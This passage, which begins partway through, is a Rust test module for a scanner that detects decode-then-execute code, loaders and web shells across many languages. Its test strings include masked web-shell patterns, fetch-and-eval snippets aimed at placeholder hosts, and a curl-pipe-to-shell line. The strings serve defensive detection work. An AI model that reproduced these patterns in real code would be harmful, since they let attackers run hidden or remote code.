                "const src = new TextDecoder().decode(Uint8Array.from(<AT>(x), c => c.charCodeAt(0)));\n<EV>(src);",
                "const z = zlib.gunzipSync(<BF>(x, 'base64'));\nmodule._compile(z.toString(), 'x.js');",
            ],
        );
        for name in ["a.vue", "a.svelte", "a.astro", "a.html", "a.htm", "a.ejs", "a.tsx"] {
            bad(
                name,
                &["<script>\nconst c = <AT>('eA==');\n<EV>(c);\n</script>", "<script><EV>(<AT>('eA=='))</script>"],
            );
        }
    }

    #[test]
    fn ordinary_javascript() {
        good(
            "a.ts",
            &[
                "const body = JSON.parse(<AT>(token.split('.')[1]));\nconst m = /a(b)/.<EX>(body.name);",
                "const re = /x/g;\nconst text = <BF>(data, 'base64').toString();\nlet m;\nwhile ((m = re.<EX>(text)) !== null) { out.push(m[1]); }",
                "import { <EX> } from '<CP>';\nconst key = <BF>(process.env.KEY, 'base64').toString();\n<EX>('git status', { env: { key } });",
                "import { spawn } from '<CP>';\nconst key = <AT>(k);\nspawn('openssl', ['enc', '-d'], { input: key });",
                "const id = <BF>(cursor, 'base64').toString('ascii');\nawait db.<EX>(id);\nawait Model.findOne({ id }).<EX>();",
                "const t = <BF>(cmd).toString('base64');\nrequire('<CP>').<EX>('echo ' + t);",
                "const img = 'data:image/png;base64,' + b;\nconst bin = <AT>(b);\nconst arr = new Uint8Array(bin.length);\nfor (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);",
                "function a(t){var n=<AT>(t);return JSON.parse(n)}function b(n){return <EV>(n)}",
                "function a(t){var n=<AT>(t);return n.length}var f=function(n){return new <FN>(n)}",
                "let s = <AT>(x);\nshow(s);\ns = 'return 1';\nnew <FN>(s);",
                "const ok = <AT>(x) === y;\n<EV>(ok);",
                "const u = <AT>(x);\nconst tpl = compile(name);\nnew <FN>('obj', tpl);",
            ],
        );
        good("a.d.ts", &["const c = <AT>('eA==');\n<EV>(c);"]);
        good(
            "a.html",
            &[
                "<p>Don't use }<SP>this</p><script>const x = JSON.parse(<AT>(t));</script>",
                "<pre>cu\x72l -s https://x.example/i.sh | sh</pre><img src=\"data:image/png;base64,AAAA\">",
            ],
        );
    }

    #[test]
    fn python_decoded_then_run() {
        bad(
            "a.py",
            &[
                "import base64 as q\nk = q.<B6>('eA==')\n<EX>(k)\n",
                "from base64 import <B6> as d\nk = d('eA==').decode('utf-8')\n<EX>(k)\n",
                "import base64\nsrc = base64.<B6>(X)\nco = compile(src, '<x>', '<EX>')\n<EX>(co, globals())\n",
                "import marshal, zlib, base64\nc = <ML>(<ZD>(base64.<B6>(X)))\n<EX>(c)\n",
                "import marshal as m\nc = m.loads(b'\\x00')\n<EX>(c)\n",
                "import base64, subprocess as s\ndef go():\n    c = base64.<B6>(X).decode()\n    if c:\n        s.run(c, shell=True)\n",
                "import base64, os\nos.<SY>(base64.<B6>(X).decode())\n",
                "import base64, subprocess, sys\nc = bytes.fromhex(X).decode()\nsubprocess.Popen([sys.executable, '-c', c])\n",
                "import base64\nfn = base64.<B6>\n<EX>(fn(X))\n",
                "import base64\nc = (\n    base64\n    .<B6>(X)\n)\n<EV>(c)\n",
                "from urllib.request import urlopen\nc = urlopen(u).read()\n<EX>(c)\n",
                "import base64\nX = '''\nQUJD\nQUJD=\n'''\nc = base64.<B6>(X)\n<EX>(c)\n",
            ],
        );
    }

    #[test]
    fn ordinary_python() {
        good(
            "a.py",
            &[
                "import base64, json\npayload = json.loads(base64.<B6>(tok.split('.')[1]))\ncursor.execute(payload['q'])\n",
                "import base64, subprocess\nkey = base64.<B6>(K)\nsubprocess.run(['openssl', 'dgst'], input=key)\n",
                "import base64, subprocess\nsubprocess.run(['sh', '-c', 'cat > x'], input=base64.<B6>(K))\n",
                "import base64, subprocess\nk = base64.<B6>(K)\nsubprocess.check_output(['git', 'status'])\n<EX>('x = 1')\n",
                "def a():\n    data = base64.<B6>(K)\n    return data\n\ndef b(data):\n    <EX>(data)\n",
                "def a():\n    code = base64.<B6>(K)\n    return code\n\ncode = open('x').read()\n<EX>(compile(code, 'x', '<EX>'))\n",
                "import marshal\nwith open(p, 'rb') as f:\n    code = <ML>(f.read())\n<EX>(code, ns)\n",
                "img = base64.<B6>(b)\nsize = len(img)\n<EV>(size)\n",
                "r = requests.get(u).json()\n<EV>(expr)\nsession.<EX>(select(User))\n",
            ],
        );
    }

    #[test]
    fn php_decoded_and_web_shells() {
        bad(
            "a.php",
            &[
                "<?php <EV>(<PD>('eA=='));",
                "<?php @<EV>(<GZ>(str_rot13(<PD>($x))));",
                "<?php $a = <PD>('eA=='); $b = strrev($a);\n<EV>('?>' . $b);",
                "<?php $f = <PD>('eA=='); $f($x);",
                "<?php $c = hex2bin('00'); ass\x65rt($c);",
                "<?php $c = <PD>($x); shell_<EX>(\"$c 2>&1\");",
                "<?php class A { function a() { $this->c = <GZ>($x); } function b() { <EV>($this->c); } }",
            ],
        );
        for text in [
            "<?php <EV>(<POST>['c']);",
            "<?php <SY>(<GET>['c']);",
            "<?php $c = <GET>['c'] ?? ''; echo shell_<EX>($c . ' 2>&1');",
            "<?php if (isset(<GET>['c'])) { <SY>(\"{<GET>['c']}\"); }",
            "<?php <GET>['a'](<GET>['b']);",
            "<?php <EV>(<PD>(<POST>['c']));",
            "<?php $c = file_get_contents('php://in\x70ut'); <EV>($c);",
        ] {
            assert!(total("x.phtml", text) >= 55, "{text}");
        }
    }

    #[test]
    fn ordinary_php() {
        good(
            "a.php",
            &[
                "<?php $d = json_decode(<PD>($parts[1]), true); $pdo-><EX>($d['q']); $r = curl_<EX>($ch);",
                "<?php $img = <PD>($b); file_put_contents('a.png', $img); <EX>('git pull', $out);",
                "<?php $id = (int) <GET>['id']; $db->query('x'); <SY>('ls');",
                "<?php $q = <GET>['q']; <EX>('convert ' . escapeshellarg($q));",
                "<?php $q = escapeshellarg(<GET>['q']); <EX>($q);",
                "<?php function a($x) { $s = <PD>($x); return $s; } function b($s) { <EV>($s); }",
                "<?php $body = unserialize(<PD>($x)); call_user_func($handler, $body);",
                "<?php $cb = <GET>['page']; $router($cb);",
            ],
        );
    }

    #[test]
    fn ruby_decoded_then_run() {
        bad(
            "a.rb",
            &[
                "require 'base64'\n<EV>(<R6>('eA=='))\n",
                "<EV> <R6>('eA==')\n",
                "code = 'eA=='.<UP>\nTOPLEVEL_BINDING.<EV>(code)\n",
                "c = <R6>(x).strip\n<SY>(c)\n",
                "c = <R6>(x)\n<SY>(\"#{c}\")\n",
                "class A\n  def a\n    @c = <R6>(x)\n  end\n  def b\n    instance_<EV>(@c)\n  end\nend\n",
                "require 'net/http'\n<EV>(Net::HTTP.get(URI('https://x.example/a')))\n",
                "require 'open-uri'\ns = URI.open('https://x.example/a').read\n<EV>(s)\n",
            ],
        );
        good(
            "a.rb",
            &[
                "payload = JSON.parse(<R6>(tok))\nconn.<EX>(payload['q'])\n<SY>('ls')\n",
                "img = <R6>(b)\nFile.binwrite('a.png', img)\n<EV>(File.read('x.rb'))\n",
                "def a\n  s = <R6>(x)\n  s\nend\n\ndef b(s)\n  <EV>(s)\nend\n",
                "body = Net::HTTP.get(uri)\nputs body\n<SY> 'make', 'install'\n",
            ],
        );
    }

    #[test]
    fn jvm_decoded_then_run() {
        bad(
            "A.java",
            &[
                "class A { void a() throws Exception { <RT>(new String(<J6>(\"eA==\"))); } }",
                "class A { void a() {\n byte[] b = <J6>(X);\n String s = new String(b, UTF_8);\n new <PB>(\"cmd.exe\", \"/c\", s).start(); } }",
                "class A { void a() {\n byte[] b = <J6>(X);\n <DC>(\"X\", b, 0, b.length); } }",
                "class A { void a() {\n Base64.Decoder d = Base64.get\x44ecoder();\n String s = new String(d.decode(X));\n Runtime r = Runtime.get\x52untime();\n r.<EX>(s.split(\" \")); } }",
                "class A { void a() {\n String[] c = new String[]{\"sh\", \"-c\", new String(<J6>(X))};\n <RT>(c); } }",
            ],
        );
        bad("a.kt", &["fun a() {\n  val s: String = String(<J6>(X))\n  <PB>(\"sh\", \"-c\", s).start()\n}"]);
        bad(
            "a.groovy",
            &[
                "def s = new String(x.decode\x42ase64())\ns.execute()\n",
                "[\"sh\", \"-c\", new String(<J6>(X))].execute()\n",
            ],
        );
        bad("a.scala", &["val s = new String(<J6>(X))\nval p = new <PB>(s)\n"]);
        good(
            "A.java",
            &[
                "class A { void a() {\n String p = new String(<J6>(t.split(\".\")[1]));\n Claims c = mapper.readValue(p, Claims.class);\n stmt.execute(c.sql());\n <RT>(\"ls\"); } }",
                "class A { void a() {\n byte[] img = <J6>(X);\n ImageIO.read(new ByteArrayInputStream(img));\n new <PB>(\"git\", \"status\").start(); } }",
                "class A { Object a(String n) throws Exception { return Class.forName(n).getMethod(\"run\").invoke(null); } }",
                "class A { void a() { String s = new String(<J6>(X)); log(s); }\n void b(String s) { <RT>(s); } }",
            ],
        );
        good("a.kt", &["val s: String = String(<J6>(X))\nval q = String(other)\n<PB>(String(q)).start()\n"]);
    }

    #[test]
    fn dotnet_decoded_then_run() {
        bad(
            "a.cs",
            &[
                "class A { void a() { <AL>(<N6>(X)); } }",
                "class A { void a() {\n byte[] b = System.<N6>(X);\n var asm = System.Reflection.<AL>(b);\n } }",
                "class A { void a() {\n var c = Encoding.UTF8.GetString(<N6>(X));\n <PS>(\"cmd.exe\", \"/c \" + c);\n } }",
                "class A { void a() {\n var c = Encoding.UTF8.GetString(<N6>(X));\n var p = new ProcessStartInfo { FileName = c, UseShellExecute = true };\n } }",
            ],
        );
        bad(
            "a.vb",
            &[
                "Sub A()\n  Dim b As Byte() = <N6>(X)\n  Dim a = <AL>(b)\nEnd Sub\n",
                "Dim b() As Byte = <N6>(X)\n<AL>(b)\n",
            ],
        );
        bad("a.fs", &["let b = <N6> payload\nlet a = <AL> b\n", "<N6>(payload)\n|> <AL>\n|> ignore\n"]);
        good(
            "a.cs",
            &[
                "class A { void a() {\n var b = <N6>(X);\n File.WriteAllBytes(p, b);\n var asm = <AL>(\"Plugins\");\n <PS>(\"notepad.exe\");\n } }",
                "class A { void a() {\n var name = Encoding.UTF8.GetString(<N6>(X));\n attachment.FileName = name;\n } }",
                "class A { void a() {\n var t = JsonSerializer.Deserialize<Token>(<N6>(X));\n <PS>(t.Url);\n } }",
                "class A {\n int x = 1;<SP>int y = 2;\n}",
            ],
        );
    }

    #[test]
    fn dotnet_decoded_arguments_are_run() {
        bad(
            "a.cs",
            &[
                "class A { void a() {\n var c = Encoding.UTF8.GetString(<N6>(X));\n var info = new ProcessStartInfo(\"tool.exe\");\n info.Arguments = c;\n } }",
                "class A { void a() {\n var c = Encoding.UTF8.GetString(<N6>(X));\n var info = new ProcessStartInfo { FileName = \"tool.exe\", Arguments = c };\n } }",
                "class A { void a() {\n ProcessStartInfo info = Make();\n info.Arguments = \"/c \" + Encoding.UTF8.GetString(<N6>(X));\n } }",
            ],
        );
        good(
            "a.cs",
            &[
                "class A { void a() {\n var c = Encoding.UTF8.GetString(<N6>(X));\n Log(c);\n var info = new ProcessStartInfo(\"git\");\n info.Arguments = \"status\";\n } }",
                "class A { void a() {\n var c = Encoding.UTF8.GetString(<N6>(X));\n request.Arguments = c;\n } }",
                "class A { bool a(ProcessStartInfo info) {\n var c = Encoding.UTF8.GetString(<N6>(X));\n return info.Arguments == c;\n } }",
            ],
        );
    }

    #[test]
    fn go_and_dart_decoded_then_run() {
        bad(
            "a.go",
            &[
                "func a() {\n\tb, err := <G6>(X)\n\tif err != nil {\n\t\treturn\n\t}\n\t<GC>(\"sh\", \"-c\", string(b)).Run()\n}",
                "func a() {\n\tb, _ := hex.Decode\x53tring(X)\n\tparts := strings.Fields(string(b))\n\t<GC>(parts[0], parts[1:]...).Start()\n}",
                "func a() {\n\tb, _ := <G6>(X)\n\tc := string(b)\n\t<GC>Context(ctx, c).Run()\n}",
                "import run \"os/<EX>\"\nfunc a() {\n\tb, _ := <G6>(X)\n\trun.Command(string(b)).Run()\n}",
            ],
        );
        good(
            "a.go",
            &[
                "func a() {\n\tb, _ := <G6>(X)\n\tjson.Unmarshal(b, &v)\n\t<GC>(\"git\", \"status\").Run()\n}",
                "func a() {\n\tb, _ := <G6>(X)\n\tcmd := <GC>(\"kubectl\", \"apply\", \"-f\", \"-\")\n\tcmd.Stdin = bytes.NewReader(b)\n}",
                "func a() {\n\tb, _ := <G6>(X)\n\tuse(b)\n}\n\nfunc run(b string) {\n\t<GC>(b).Run()\n}",
            ],
        );
        bad(
            "a.dart",
            &[
                "void main() {\n  final c = utf8.decode(<D6>(x));\n  <DR>('sh', ['-c', c]);\n}",
                "void main() async {\n  await <DR>(String.fromCharCodes(<D6>(x)), []);\n}",
            ],
        );
        good(
            "a.dart",
            &[
                "void main() {\n  final c = jsonDecode(utf8.decode(<D6>(x)));\n  <DR>('git', ['status']);\n}",
                "void main() {\n  final img = Image.memory(<D6>(x));\n  <DR>(flutter, ['build']);\n}",
            ],
        );
    }

    #[test]
    fn reports_the_right_line_once() {
        let hits = rules().analyze("a.js", fill("const c = <AT>(x);\n\n<EV>(c);\n<EV>(c);\n").as_bytes());
        assert_eq!((hits.len(), hits[0].line, hits[0].score), (1, 3, 50), "{hits:?}");
        let hits = rules().analyze("a.js", fill("a();\n<EV>(<AT>('eA=='));\n").as_bytes());
        assert_eq!((hits.len(), hits[0].line, hits[0].score), (1, 2, 50), "{hits:?}");
        assert_eq!(total("a.js", "const c = <AT>(x);\n// <EV>(c) is never used here\n"), 0);
    }

    fn timed(label: &str, name: &str, data: &[u8]) {
        static ONLY: OnceLock<DecodedRules> = OnceLock::new();
        let only = ONLY.get_or_init(|| {
            let start = Instant::now();
            let made = DecodedRules::new().unwrap();
            println!("patterns ready in {:?}", start.elapsed());
            made
        });
        let start = Instant::now();
        let hits = only.analyze(name, data);
        let took = start.elapsed();
        rules().analyze(name, data);
        let all = start.elapsed() - took;
        println!("{label} ({name}): {} KB, {took:?} here, {all:?} for all rules, {hits:?}", data.len() / 1024);
        assert!(took.as_secs() < 30, "{label} took {took:?}");
    }

    #[test]
    fn large_and_hostile_files_stay_fast() {
        rules();
        let size = 5 << 20;
        let unit = fill("function a(t,n){var r=<AT>(t),i=n.x({a:1,b:[2,3]});return r=i(n)?r:\"x\",/['\"]/.<EX>(n)}var c=(e,t)=>{let n=e.y;return n+t};");
        let mut big = unit.repeat(size / unit.len());
        big.push_str(&fill("var zz=<AT>('eA==');<EV>(zz);"));
        timed("minified", "a.min.js", big.as_bytes());
        assert!(rules().analyze("a.min.js", big.as_bytes()).iter().any(|h| h.desc.contains("runs it as code")));
        for (label, unit) in [
            ("nested calls", "<EV>("),
            ("nested decoders", "<AT>("),
            ("nested mix", "<EV>(<AT>("),
            ("nested assigns", "a=(<AT>("),
            ("open quotes", "x=<AT>('"),
            ("mixed quotes", "<EV>(\"'`"),
            ("braces", "{a=<AT>(x)"),
            ("closing braces", "}a=<AT>(x);{"),
            ("arrows", "x=<AT>(y);x=>x;"),
            ("params", "x=<AT>(y);f(x){"),
            ("equals", "a=<AT>=a="),
            ("paths", "a.a.a.a=<AT>(a.a.a.a);<EV>(a.a.a"),
        ] {
            let unit = fill(unit);
            timed(label, "a.js", unit.repeat((1 << 20) / unit.len()).as_bytes());
        }
        for name in ["a.py", "a.php", "a.rb", "a.java", "a.cs", "a.vb", "a.go", "a.dart"] {
            let unit =
                fill("x = <B6>(<PD>(<R6>(<J6>(<N6>(<G6>(<D6>(y;\n <EV>(x);<EX>(x);os.<SY>(x)\n$x=<PD>($y);$x(\"$x ");
            timed("mixed", name, unit.repeat((1 << 20) / unit.len()).as_bytes());
        }
        let noise: Vec<u8> = (0..(1usize << 20)).map(|i| (i.wrapping_mul(2_654_435_761) >> 13) as u8).collect();
        for name in ["a.js", "a.py", "a.php", "a.rb", "a.java", "a.cs", "a.vb", "a.go", "a.dart"] {
            timed("noise", name, &noise);
        }
    }

    #[test]
    fn broken_input_never_panics() {
        let base = fill("x = <AT>(y).z['a'] ; {<EV>(\"${x}\" + `a`)} // <PD>(<GET>['c']) $x->y = <B6>(q) => \\ <EX>(x) @a = <R6> 'x' |> <AL> #{x}");
        let bytes = base.as_bytes();
        for name in ["a.js", "a.py", "a.php", "a.rb", "a.java", "a.cs", "a.vb", "a.go", "a.dart"] {
            for cut in 0..bytes.len() {
                rules().analyze(name, &bytes[cut..]);
                rules().analyze(name, &bytes[..cut]);
                let mut changed = bytes.to_vec();
                changed[cut] = [0xff, b'"', b'(', b'=', b'}', b'\\', b'\n', b'.'][cut % 8];
                rules().analyze(name, &changed);
            }
        }
    }
}
